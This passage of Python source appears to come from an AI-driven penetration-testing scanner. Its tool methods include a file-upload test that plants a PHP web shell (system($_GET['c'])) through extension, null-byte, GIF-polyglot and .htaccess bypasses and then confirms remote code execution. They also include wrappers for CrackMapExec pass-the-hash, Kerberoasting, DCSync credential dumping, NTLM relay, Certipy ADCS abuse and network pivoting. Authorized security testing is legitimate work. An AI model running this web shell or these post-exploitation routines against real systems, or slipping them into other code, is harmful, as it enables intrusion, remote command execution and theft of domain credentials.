            # Test GraphQL subscriptions (WebSocket upgrade at GraphQL endpoint)
            sub_url = gql_endpoint.replace("http://", "ws://").replace("https://", "wss://")
            out_s, _, _ = self._ssh(
                f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
                f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
                f"-H 'Sec-WebSocket-Version: 13' "
                f"-H 'Sec-WebSocket-Protocol: graphql-ws' "
                f"{self._sanitize_shell_arg(gql_endpoint)} 2>/dev/null | head -20",
                timeout=10)
            resp_s = out_s or ""
            if "101" in resp_s or "switching" in resp_s.lower():
                results.append(f"[!] GraphQL SUBSCRIPTIONS active (WebSocket) at {gql_endpoint}")
                results.append("[*] Test subscription auth separately for data leakage")

        return True, "\n".join(results) if results else "[*] No GraphQL endpoints found."

    def _tool_file_upload_test(self, args: dict) -> tuple[bool, str]:
        """Deep unrestricted-file-upload test that VERIFIES code execution, not just
        acceptance. Uploads a PHP web-shell (echoing a unique canary) under a matrix
        of extension/content-type/magic-byte bypasses, harvests any stored path from
        the response, then fetches the uploaded file across common upload dirs and
        confirms the canary is EXECUTED (returned without the <?php source) → RCE.
        Auth-aware. Args: url, field."""
        import uuid as _uuid
        import urllib.parse as _up
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        field = args.get("field", "file")
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        canary = "up" + _uuid.uuid4().hex[:8]
        php_shell = f"<?php echo '{canary}'; if(isset($_GET['c']))system($_GET['c']); ?>"
        gif_poly = f"GIF89a;\n{php_shell}"

        # (filename, content, mime) — extension / double-ext / null-byte / case /
        # trailing-dot / magic-byte / .htaccess bypasses.
        tests = [
            (f"{canary}.php", php_shell, "application/x-php"),
            (f"{canary}.php.jpg", php_shell, "image/jpeg"),
            (f"{canary}.phtml", php_shell, "application/octet-stream"),
            (f"{canary}.pHp", php_shell, "image/png"),
            (f"{canary}.php%00.jpg", php_shell, "image/jpeg"),
            (f"{canary}.php.", php_shell, "application/x-php"),
            (f"{canary}.phar", php_shell, "image/jpeg"),
            (f"{canary}.gif", gif_poly, "image/gif"),
            (f"{canary}.svg", f'<svg xmlns="http://www.w3.org/2000/svg"><script>/*{canary}*/</script></svg>', "image/svg+xml"),
            (".htaccess", "AddType application/x-httpd-php .jpg", "text/plain"),
        ]

        uploaded_paths, accepted = set(), []
        for filename, content, mime in tests:
            spec = f"{field}=@-;filename={filename};type={mime}"
            out, err, _ = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(url)} "
                f"-F {self._sanitize_shell_arg(spec)}{cookie}{auth} "
                f"<<< {self._sanitize_shell_arg(content)} 2>/dev/null | head -80",
                timeout=20)
            resp = out or err or ""
            for m in re.finditer(r'([/\w.\-]+\.(?:php[3457]?|phtml|phar|jpg|png|gif|svg))', resp):
                uploaded_paths.add(m.group(1))
            if canary.lower() in resp.lower() or "success" in resp.lower() or "uploaded" in resp.lower():
                accepted.append(filename)

        # Build candidate execution URLs: harvested paths + common upload directories.
        pu = _up.urlparse(url)
        origin = f"{pu.scheme}://{pu.netloc}"
        dir_base = origin + (pu.path.rsplit("/", 1)[0] if "/" in pu.path else "")
        candidates = set()
        for p in uploaded_paths:
            if p.startswith("http"):
                candidates.add(p)
            elif p.startswith("/"):
                candidates.add(origin + p)
            else:
                candidates.add(f"{dir_base}/{p}")
        exec_names = [t[0].split("%00")[0] for t in tests if t[0].endswith((".php", ".phtml", ".phar", ".gif", ".jpg"))]
        for d in ("uploads", "upload", "files", "file", "images", "img", "media", "tmp", "avatars", "documents", "assets"):
            for nm in exec_names:
                candidates.add(f"{origin}/{d}/{nm}")
                candidates.add(f"{dir_base}/{d}/{nm}")

        # Verify EXECUTION: canary returned bare (not the <?php source, not the echo literal).
        for c in list(candidates)[:30]:
            cu = self._validate_url(c)
            if not cu:
                continue
            out, _, _ = self._curl(cu, include_response_headers=False, follow=False, timeout=10)
            body = out or ""
            if canary in body and "<?php" not in body and f"'{canary}'" not in body:
                return True, self._truncate(
                    f"[!!!] FILE UPLOAD → RCE CONFIRMED! The uploaded PHP web-shell EXECUTES at:\n{cu}\n"
                    f"Canary '{canary}' was returned as executed output (source not shown).\n"
                    f"Append ?c=<command> for arbitrary command execution.")

        if accepted:
            msg = f"[!] File upload accepts dangerous file types: {', '.join(accepted[:8])}.\n"
            if uploaded_paths:
                msg += f"Stored path(s) seen in response: {', '.join(list(uploaded_paths)[:6])}.\n"
            msg += ("Execution NOT auto-confirmed — locate the upload dir and fetch the shell "
                    "(or check if it is served with a code content-type). Still a likely finding.")
            return True, self._truncate(msg)
        return True, "[*] No dangerous file upload confirmed (uploads rejected and no shell executed)."

    def _tool_login(self, args: dict) -> tuple[bool, str]:
        """Commit a new session only after anonymous/authenticated protected-page proof."""
        prior_cookies = dict(getattr(self, "_auth_cookies", {}) or {})
        self._last_login_verification = {"verified": False, "status": "unverified", "reason": "verification_required", "role": "unverified"}
        from agenticscanner.infra.auth_verification import (
            validate_login_verification, evaluate_login_verification,
            parse_raw_http_response, build_login_fields,
        )
        from urllib.parse import urlencode
        from uuid import uuid4
        try:
            config = validate_login_verification(args.get("url", ""), args.get("verify_url", ""),
                                                args.get("success_marker", ""), args.get("role", "user"))
        except ValueError:
            return False, "Login unverified: valid same-origin verify_url and success_marker are required; existing session is unchanged."
        self._last_login_verification.update(reason="login_attempt_incomplete", role=config["role"])
        for target in (config["login_url"], config["verify_url"]):
            if not self._validate_url(target):
                return False, "Login unverified: invalid verification target."
            if self._check_scope({"url": target}):
                return False, "Login unverified: verification target is outside scope."
        user_field, pass_field = str(args.get("user_field", "username")), str(args.get("pass_field", "password"))
        username, password = str(args.get("username", "")), str(args.get("password", ""))
        jar = "/tmp/scanner_auth_" + uuid4().hex + ".txt"
        def fetch(target, cookie_args=""):
            output, error, code = self._ssh(
                f"curl -q -s -i --max-redirs 0 --max-time 20 {cookie_args} {self._sanitize_shell_arg(target)}", timeout=25)
            response = parse_raw_http_response(output or "", exit_code=code, error=error or "")
            response["url"] = target
            return response
        anonymous = fetch(config["verify_url"])
        page = fetch(config["login_url"], f"-c {jar} -b {jar}")
        if page["error"] or not 200 <= page["status"] < 300:
            return False, "Login unverified: login form unavailable; existing session unchanged."
        try:
            fields = build_login_fields(page["body"], user_field, pass_field, username, password,
                                        str(args.get("extra_data", "")))
        except ValueError:
            return False, "Login unverified: ambiguous or invalid login form; existing session unchanged."
        output, error, code = self._ssh(
            f"curl -q -s -i --max-redirs 0 --max-time 20 -b {jar} -c {jar} -X POST "
            f"-H 'Content-Type: application/x-www-form-urlencoded' "
            f"-d {self._sanitize_shell_arg(urlencode(fields))} {self._sanitize_shell_arg(config['login_url'])}", timeout=25)
        posted = parse_raw_http_response(output or "", exit_code=code, error=error or "")
        if posted["error"] or not 200 <= posted["status"] < 400:
            return False, "Login unverified: login submission failed; existing session unchanged."
        authenticated = fetch(config["verify_url"], f"-b {jar} -c {jar}")
        proof = evaluate_login_verification(config, anonymous, authenticated)
        self._last_login_verification = proof
        if not proof["verified"]:
            return False, "Login unverified: " + proof["reason"] + "; KEEPING existing session unchanged."
        jar_text, jar_error, jar_code = self._ssh(f"cat {jar}", timeout=10)
        loaded = self._load_cookie_jar(jar_text or "") if jar_code == 0 and not jar_error else {}
        if not loaded:
            return False, "Login unverified: verified session cookies could not be imported; existing session unchanged."
        # Replace identity cookies, but preserve explicit non-auth application state such as
        # security/locale/feature cookies supplied before login. The bench exposed that dropping
        # these changed a requested high-security session back to the application's default.
        preserved = {
            key: value for key, value in prior_cookies.items()
            if not re.search(r"sess|sid|auth|token|jwt|cookie", key, re.I)
        }
        self._auth_cookies = {**dict(loaded), **preserved}
        self._auth_headers = {key: value for key, value in self._auth_headers.items()
                              if key.lower() not in {"cookie", "authorization"}}
        self._last_authenticated = True
        self._auth_login = {"url": config["login_url"], "username": username, "password": password,
                            "user_field": user_field, "pass_field": pass_field,
                            "extra_data": str(args.get("extra_data", "")),
                            "verify_url": config["verify_url"], "success_marker": config["success_marker"], "role": config["role"]}
        if getattr(self, "_engine_ref", None):
            self._engine_ref._auth_cookies = dict(self._auth_cookies)
            self._engine_ref._auth_headers = dict(self._auth_headers)
        message = "Authenticated session verified against protected page for role " + config["role"] + "."
        if str(args.get("recrawl", "true")).lower() not in {"false", "0", "no"}:
            message += self._post_auth_recrawl()
        return True, message

    def _login_with_cookie_jar(self, args: dict, config: dict, prior_cookies: dict) -> tuple[bool, str]:
        """Login using an in-memory cookie jar and the shared curl helper."""
        from http.cookies import SimpleCookie
        from urllib.parse import urlencode
        from agenticscanner.infra.auth_verification import (
            build_login_fields, evaluate_login_verification, parse_raw_http_response,
        )

        jar = {}

        def fetch(target, *, method="GET", data=None, use_jar=False, content_type=""):
            headers = {}
            if use_jar and jar:
                headers["Cookie"] = "; ".join(f"{key}={value}" for key, value in jar.items())
            if content_type:
                headers["Content-Type"] = content_type
            output, error, code = self._curl(
                target, method=method, data=data, headers=headers, use_auth=False,
                follow=False, include_response_headers=True, timeout=25,
            )
            response = parse_raw_http_response(output or "", exit_code=code, error=error or "")
            response["url"] = target
            for line in (output or "").splitlines():
                if line.lower().startswith("set-cookie:"):
                    try:
                        parsed = SimpleCookie()
                        parsed.load(line.split(":", 1)[1].strip())
                        for key, morsel in parsed.items():
                            jar[key] = morsel.value
                    except (ValueError, TypeError):
                        continue
            return response

        anonymous = fetch(config["verify_url"])
        page = fetch(config["login_url"], use_jar=True)
        if page["error"] or not 200 <= page["status"] < 300:
            return False, "Login unverified: login form unavailable; existing session unchanged."
        try:
            fields = build_login_fields(
                page["body"], str(args.get("user_field", "username")),
                str(args.get("pass_field", "password")), str(args.get("username", "")),
                str(args.get("password", "")), str(args.get("extra_data", "")),
            )
        except ValueError:
            return False, "Login unverified: ambiguous or invalid login form; existing session unchanged."
        posted = fetch(
            config["login_url"], method="POST", data=urlencode(fields), use_jar=True,
            content_type="application/x-www-form-urlencoded",
        )
        if posted["error"] or not 200 <= posted["status"] < 400:
            return False, "Login unverified: login submission failed; existing session unchanged."
        authenticated = fetch(config["verify_url"], use_jar=True)
        proof = evaluate_login_verification(config, anonymous, authenticated)
        self._last_login_verification = proof
        if not proof["verified"]:
            return False, "Login unverified: " + proof["reason"] + "; KEEPING existing session unchanged."
        if not jar:
            return False, "Login unverified: verified session cookies could not be imported; existing session unchanged."
        preserved = {
            key: value for key, value in prior_cookies.items()
            if not re.search(r"sess|sid|auth|token|jwt|cookie", key, re.I)
        }
        self._auth_cookies = {**jar, **preserved}
        self._auth_headers = {
            key: value for key, value in self._auth_headers.items()
            if key.lower() not in {"cookie", "authorization"}
        }
        self._last_authenticated = True
        self._auth_login = {
            "url": config["login_url"], "username": str(args.get("username", "")),
            "password": str(args.get("password", "")),
            "user_field": str(args.get("user_field", "username")),
            "pass_field": str(args.get("pass_field", "password")),
            "extra_data": str(args.get("extra_data", "")),
            "verify_url": config["verify_url"], "success_marker": config["success_marker"],
            "role": config["role"], "recrawl": str(args.get("recrawl", "false")),
        }
        if getattr(self, "_engine_ref", None):
            self._engine_ref._auth_cookies = dict(self._auth_cookies)
            self._engine_ref._auth_headers = dict(self._auth_headers)
        message = "Authenticated session verified against protected page for role " + config["role"] + "."
        if str(args.get("recrawl", "true")).lower() not in {"false", "0", "no"}:
            message += self._post_auth_recrawl()
        return True, message

    def _tool_set_auth(self, args: dict) -> tuple[bool, str]:
        """Set authentication cookies/headers for authenticated scanning."""
        cookies_str = args.get("cookies", "")
        headers_str = args.get("headers", "")
        if cookies_str or headers_str:
            self._last_authenticated = False
            self._auth_login = {}
        
        if cookies_str:
            for cookie in cookies_str.split(";"):
                cookie = cookie.strip()
                if "=" in cookie:
                    k, v = cookie.split("=", 1)
                    self._auth_cookies[k.strip()] = v.strip()
        
        if headers_str:
            for header in headers_str.split("|"):
                header = header.strip()
                if ":" in header:
                    k, v = header.split(":", 1)
                    self._auth_headers[k.strip()] = v.strip()
        
        # M12: Propagate auth to engine
        if hasattr(self, '_engine_ref') and self._engine_ref:
            self._engine_ref._auth_cookies.update(self._auth_cookies)
            self._engine_ref._auth_headers.update(self._auth_headers)

        result = f"Auth configured: {len(self._auth_cookies)} cookies, {len(self._auth_headers)} headers"
        # Map the authenticated surface now that a session is set.
        recrawl = str(args.get("recrawl", "true")).lower() not in ("false", "0", "no")
        if recrawl and (self._auth_cookies or self._auth_headers):
            result += self._post_auth_recrawl()
        return True, result

    def _post_auth_recrawl(self, max_pages: int = 15) -> str:
        """After a successful authentication, immediately map the AUTHENTICATED
        attack surface so the exploitation phase can reach post-login endpoints —
        where most real-world bugs live. Best-effort: never fails the login."""
        try:
            base = self._get_target()
            if not base:
                return ""
            ok, out = self._tool_crawl_and_extract_params({"url": base, "max_pages": max_pages})
            first = out.splitlines()[0] if (ok and out) else ""
            # CRAWL-1: the curl crawler can miss the JS/post-login menu; also run the proven
            # AUTHENTICATED deep render-crawl (headless browser) and fold its forms into the KB.
            rc_added = 0
            try:
                rc_added = self._ingest_render_crawl_forms(base, max_pages=max(max_pages, 18))
            except Exception as _re:
                logger.debug(f"[post-auth render-crawl] {_re}")
            if first or rc_added:
                return (f"\n[authed re-crawl] {first} render-crawl added {rc_added} authenticated "
                        f"form-param(s) to the KB — test them.")
        except Exception as _e:
            logger.debug(f"[post-auth recrawl] {_e}")
        return ""

    # -- NETWORK POST-EXPLOITATION TOOLS --

    def _tool_crackmapexec(self, args: dict) -> tuple[bool, str]:
        """CrackMapExec for SMB/WinRM/LDAP enumeration and exploitation."""
        try:
            from agenticscanner.tools.network_tools import CrackMapExecTool
            cme = CrackMapExecTool()
        except Exception as e:
            return False, f"CrackMapExecTool unavailable: {e}"

        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"

        username = args.get("username", "")
        password = args.get("password", "")
        hash_ = args.get("hash", "")
        domain = args.get("domain", "")
        mode = args.get("mode", "smb_enum")
        command = args.get("command", "")
        exec_method = args.get("exec_method", "smbexec")

        try:
            if mode == "smb_enum":
                result = cme.smb_enum(target, username, password, hash_, domain)
            elif mode == "smb_spray":
                users_file = args.get("users_file", "")
                if not users_file:
                    return False, "ERROR: users_file required for spray"
                result = cme.smb_spray(target, users_file, password, domain)
            elif mode == "smb_pth":
                if not username or not hash_:
                    return False, "ERROR: username and hash required for pass-the-hash"
                result = cme.smb_pth(target, username, hash_, domain, command, exec_method)
            elif mode == "ldap_enum":
                result = cme.ldap_enum(target, username, password, domain)
            elif mode == "winrm_exec":
                if not username or not command:
                    return False, "ERROR: username and command required for winrm_exec"
                result = cme.winrm_exec(target, username, password, hash_, domain, command)
            elif mode == "mssql_enum":
                result = cme.mssql_enum(target, username, password, domain)
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"CrackMapExec error: {e}"

    def _tool_kerberoast(self, args: dict) -> tuple[bool, str]:
        """Kerberoasting and AS-REP roasting."""
        try:
            from agenticscanner.tools.network_tools import KerberoastTool
            krb = KerberoastTool()
        except Exception as e:
            return False, f"KerberoastTool unavailable: {e}"

        domain = args.get("domain", "")
        if not domain:
            return False, "ERROR: domain required"

        mode = args.get("mode", "get_spns")
        try:
            if mode == "get_spns":
                username = args.get("username", "")
                if not username:
                    return False, "ERROR: username required for get_spns"
                result = krb.get_spns(domain, username, args.get("password", ""),
                                      args.get("hash", ""), args.get("dc_ip", ""),
                                      args.get("output_file", ""))
            elif mode == "asrep_roast":
                users_file = args.get("users_file", "")
                if not users_file:
                    return False, "ERROR: users_file required for asrep_roast"
                result = krb.asrep_roast(domain, users_file, args.get("dc_ip", ""),
                                         args.get("output_file", ""))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"Kerberoast error: {e}"

    def _tool_dcsync(self, args: dict) -> tuple[bool, str]:
        """DCSync and secretsdump for AD credential dumping."""
        try:
            from agenticscanner.tools.network_tools import DCSyncTool
            dcs = DCSyncTool()
        except Exception as e:
            return False, f"DCSyncTool unavailable: {e}"

        domain = args.get("domain", "")
        username = args.get("username", "")
        if not domain or not username:
            return False, "ERROR: domain and username required"

        mode = args.get("mode", "dcsync")
        try:
            if mode == "dcsync":
                result = dcs.dcsync(domain, username, args.get("password", ""),
                                    args.get("hash", ""), args.get("dc_ip", ""),
                                    args.get("just_dc", True), args.get("output_file", ""))
            elif mode == "dump_local":
                target = args.get("target", "")
                if not target:
                    return False, "ERROR: target required for dump_local"
                result = dcs.dump_local(target, username, args.get("password", ""),
                                        args.get("hash", ""), args.get("domain", ""),
                                        args.get("output_file", ""))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"DCSync error: {e}"

    def _tool_bloodhound(self, args: dict) -> tuple[bool, str]:
        """BloodHound / SharpHound collection and ingestion."""
        try:
            from agenticscanner.tools.network_tools import BloodHoundTool
            bh = BloodHoundTool()
        except Exception as e:
            return False, f"BloodHoundTool unavailable: {e}"

        mode = args.get("mode", "collect")
        try:
            if mode == "collect":
                result = bh.collect(args.get("domain", ""), args.get("username", ""),
                                    args.get("password", ""), args.get("dc_ip", ""),
                                    args.get("collection_method", "All"),
                                    args.get("output_dir", "/tmp/bloodhound"))
            elif mode == "ingest":
                data_dir = args.get("data_dir", "")
                if not data_dir:
                    return False, "ERROR: data_dir required for ingest"
                result = bh.ingest(data_dir, args.get("neo4j_uri", "bolt://localhost:7687"),
                                   args.get("neo4j_user", "neo4j"), args.get("neo4j_pass", ""))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"BloodHound error: {e}"

    def _tool_pivot(self, args: dict) -> tuple[bool, str]:
        """Pivot/Proxy: Chisel, Ligolo-ng, SSHuttle, SSH dynamic forwarding."""
        try:
            from agenticscanner.tools.network_tools import PivotTool
            pivot = PivotTool()
        except Exception as e:
            return False, f"PivotTool unavailable: {e}"

        mode = args.get("mode", "chisel_client")
        try:
            if mode == "chisel_server":
                result = pivot.chisel_server(args.get("port", 8000),
                                             args.get("reverse", True),
                                             args.get("key", ""))
            elif mode == "chisel_client":
                server = args.get("server", "")
                remote_port = args.get("remote_port", 8000)
                if not server:
                    return False, "ERROR: server required for chisel_client"
                result = pivot.chisel_client(server, remote_port,
                                             args.get("local_port", 1080),
                                             args.get("reverse", True))
            elif mode == "ligolo_agent":
                connect_url = args.get("connect_url", "")
                if not connect_url:
                    return False, "ERROR: connect_url required for ligolo_agent"
                result = pivot.ligolo_agent(connect_url, args.get("tun_name", "ligolo"))
            elif mode == "sshuttle":
                target_network = args.get("target_network", "")
                ssh_user = args.get("ssh_user", "")
                ssh_host = args.get("ssh_host", "")
                if not target_network or not ssh_user or not ssh_host:
                    return False, "ERROR: target_network, ssh_user, ssh_host required"
                result = pivot.sshuttle(target_network, ssh_user, ssh_host,
                                        args.get("ssh_port", 22), args.get("ssh_key", ""))
            elif mode == "ssh_dynamic_forward":
                ssh_user = args.get("ssh_user", "")
                ssh_host = args.get("ssh_host", "")
                if not ssh_user or not ssh_host:
                    return False, "ERROR: ssh_user and ssh_host required"
                result = pivot.ssh_dynamic_forward(ssh_user, ssh_host,
                                                   args.get("local_port", 1080),
                                                   args.get("ssh_port", 22),
                                                   args.get("ssh_key", ""))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"Pivot error: {e}"

    def _tool_ntlm_relay(self, args: dict) -> tuple[bool, str]:
        """NTLM Relay via Responder + ntlmrelayx."""
        try:
            from agenticscanner.tools.network_tools import NTLMRelayTool
            ntlm = NTLMRelayTool()
        except Exception as e:
            return False, f"NTLMRelayTool unavailable: {e}"

        mode = args.get("mode", "responder")
        try:
            if mode == "responder":
                result = ntlm.responder(args.get("interface", "eth0"),
                                        args.get("analyze_mode", False))
            elif mode == "ntlmrelayx":
                target = args.get("target", "")
                if not target:
                    return False, "ERROR: target required for ntlmrelayx"
                result = ntlm.ntlmrelayx(target, args.get("relay_type", "smb"),
                                         args.get("username", ""), args.get("password", ""),
                                         args.get("domain", ""), args.get("command", ""),
                                         args.get("dump_laps", False), args.get("dump_gmsa", False))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"NTLM Relay error: {e}"

    def _tool_certipy(self, args: dict) -> tuple[bool, str]:
        """Certipy for ADCS vulnerability scanning and exploitation (ESC1-8)."""
        try:
            from agenticscanner.tools.network_tools import CertipyTool
            cert = CertipyTool()
        except Exception as e:
            return False, f"CertipyTool unavailable: {e}"

        mode = args.get("mode", "find")
        try:
            if mode == "find":
                target = args.get("target", "")
                if not target:
                    return False, "ERROR: target required for find"
                result = cert.find(target, args.get("username", ""), args.get("password", ""),
                                   args.get("hash", ""), args.get("domain", ""),
                                   args.get("dc_ip", ""), args.get("vulnerable_only", True),
                                   args.get("json_output", True))
            elif mode == "req":
                target = args.get("target", "")
                ca = args.get("ca", "")
                template = args.get("template", "")
                if not target or not ca or not template:
                    return False, "ERROR: target, ca, template required for req"
                result = cert.req(target, ca, template, args.get("username", ""),
                                  args.get("password", ""), args.get("hash", ""),
                                  args.get("domain", ""), args.get("dc_ip", ""),
                                  args.get("upn", ""), args.get("dns", ""))
            elif mode == "auth":
                target = args.get("target", "")
                pfx = args.get("pfx", "")
                if not target or not pfx:
                    return False, "ERROR: target and pfx required for auth"
                result = cert.auth(target, pfx, args.get("username", ""),
                                   args.get("domain", ""), args.get("dc_ip", ""))
            elif mode == "shadow_auto":
                target = args.get("target", "")
                account = args.get("account", "")
                if not target or not account:
                    return False, "ERROR: target and account required for shadow_auto"
                result = cert.shadow_auto(target, account, args.get("dc_ip", ""),
                                          args.get("username", ""), args.get("password", ""),
                                          args.get("hash", ""), args.get("domain", ""))
            else:
                return False, f"ERROR: Unknown mode {mode}"
            return result.success, self._truncate(result.stdout or result.stderr or "No output")
        except Exception as e:
            return False, f"Certipy error: {e}"

    # -- END OF NEW NETWORK POST-EXPLOITATION TOOLS --

    # ── Modern Recon Wrappers over SSH (Paket A3) ──

    def _run_ssh_wrapper(self, tool, target: str, timeout: int = 180, **kwargs) -> tuple[bool, str]:
        from agenticscanner.tools.recon_wrappers import format_ssh_command

        try:
            cmd = format_ssh_command(tool, target, **kwargs)
        except ValueError as exc:
            return False, f"ERROR: {exc}"
        out, err, code = self._ssh(cmd, timeout=timeout)
        parsed = tool.parse_output(out or "")
        summary = json.dumps(parsed, ensure_ascii=False)[:2000] if parsed else ""
        body = (out or err or "").strip()
        if summary:
            return code == 0, self._truncate(f"[{tool.name} parsed]\n{summary}\n\n{body}")
        return code == 0, self._truncate(body or f"{tool.name} finished with exit code {code}")

    def _tool_katana(self, args: dict) -> tuple[bool, str]:
        from agenticscanner.tools.recon_wrappers import KatanaTool

        target = args.get("target") or args.get("url") or self._get_target()
        depth = int(args.get("depth", 3))
        js_crawl = bool(args.get("js_crawl", True))
        return self._run_ssh_wrapper(KatanaTool(), target, timeout=180, depth=depth, js_crawl=js_crawl)

    def _tool_arjun(self, args: dict) -> tuple[bool, str]:
        from agenticscanner.tools.recon_wrappers import ArjunTool

        target = args.get("target") or args.get("url") or self._get_target()
        method = str(args.get("method", "GET")).upper()
        return self._run_ssh_wrapper(ArjunTool(), target, timeout=180, method=method)

    def _tool_ffuf(self, args: dict) -> tuple[bool, str]:
        from agenticscanner.tools.recon_wrappers import FfufTool

        target = args.get("target") or args.get("url") or self._get_target()
        wordlist = str(args.get("wordlist", "/usr/share/wordlists/dirb/common.txt"))
        return self._run_ssh_wrapper(FfufTool(), target, timeout=180, wordlist=wordlist)

    def _tool_xsstrike(self, args: dict) -> tuple[bool, str]:
        from agenticscanner.tools.recon_wrappers import XSStrikeTool

        target = args.get("target") or args.get("url") or self._get_target()
        crawl = bool(args.get("crawl", False))
        return self._run_ssh_wrapper(XSStrikeTool(), target, timeout=180, crawl=crawl)


